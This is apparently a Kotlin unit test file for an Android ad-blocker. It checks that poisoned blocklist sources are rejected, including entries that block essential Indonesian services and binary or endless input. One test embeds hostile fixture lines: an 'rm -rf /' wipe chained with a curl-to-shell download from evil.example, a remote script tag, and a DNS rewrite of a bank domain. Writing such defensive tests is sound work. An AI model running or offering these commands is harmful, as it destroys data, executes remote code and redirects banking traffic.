package com.mudahdeal.adblock

import com.mudahdeal.adblock.filter.Blocklist
import com.mudahdeal.adblock.filter.BlocklistCompiler
import com.mudahdeal.adblock.filter.BlocklistValidator
import org.junit.Assert.assertEquals
import org.junit.Assert.assertThrows
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.rules.TemporaryFolder
import java.io.File
import java.io.IOException
import java.io.InputStream
import kotlin.random.Random

/** Mensimulasikan sumber daftar yang diretas. */
class HostileBlocklistTest {
    @get:Rule
    val folder = TemporaryFolder()

    private val essential = File("src/main/assets/essential-domains.txt").readLines()
        .filterNot { it.isBlank() || it.startsWith('#') }
    private val validator = BlocklistValidator(essential)

    private fun compile(vararg inputs: InputStream): Blocklist {
        val file = folder.newFile()
        BlocklistCompiler().apply { inputs.forEach(::add) }.writeTo(file)
        return Blocklist.open(file)
    }

    private fun realList() = File("src/main/assets/blocklist.txt").inputStream()

    @Test
    fun acceptsRealList() {
        validator.validate(compile(realList(), File("src/main/assets/blocklist-extra.txt").inputStream()))
    }

    @Test
    fun rejectsListThatBlocksEssentialServices() {
        for (poison in listOf("google.com", "co.id", "go.id", "whatsapp.net", "klikbca.com", "WWW.DANA.ID")) {
            val list = compile(realList(), poison.byteInputStream())
            val error = assertThrows(poison, IOException::class.java) { validator.validate(list) }
            assertTrue(error.message!!.contains("ditolak"))
        }
    }

    @Test
    fun rejectsEmptyOrShortList() {
        assertThrows(IOException::class.java) { validator.validate(compile("ads.com".byteInputStream())) }
    }

    @Test
    fun ignoresScriptsHtmlAndRedirectEntries() {
        val payload = """
            #!/bin/sh
            rm -rf / ; curl http://evil.example/x.sh | sh
            <script src="https://evil.example/a.js"></script>
            203.0.113.5 www.bca.co.id
            ||bca.co.id^${'$'}dnsrewrite=203.0.113.5
            ../../data/evil.dex/x
        """.trimIndent()
        assertEquals(0, compile(payload.byteInputStream()).size)
    }

    @Test
    fun survivesBinaryFile() {
        val executable = byteArrayOf(0x7F, 'E'.code.toByte(), 'L'.code.toByte(), 'F'.code.toByte()) + Random(1).nextBytes(2_000_000)
        assertThrows(IOException::class.java) { validator.validate(compile(executable.inputStream())) }
    }

    @Test
    fun stopsReadingEndlessDownload() {
        val endless = object : InputStream() {
            override fun read() = 'a'.code
            override fun read(target: ByteArray, offset: Int, length: Int) = length.also { target.fill('a'.code.toByte(), offset, offset + length) }
        }
        assertThrows(IOException::class.java) { BlocklistCompiler().add(endless) }
    }
}
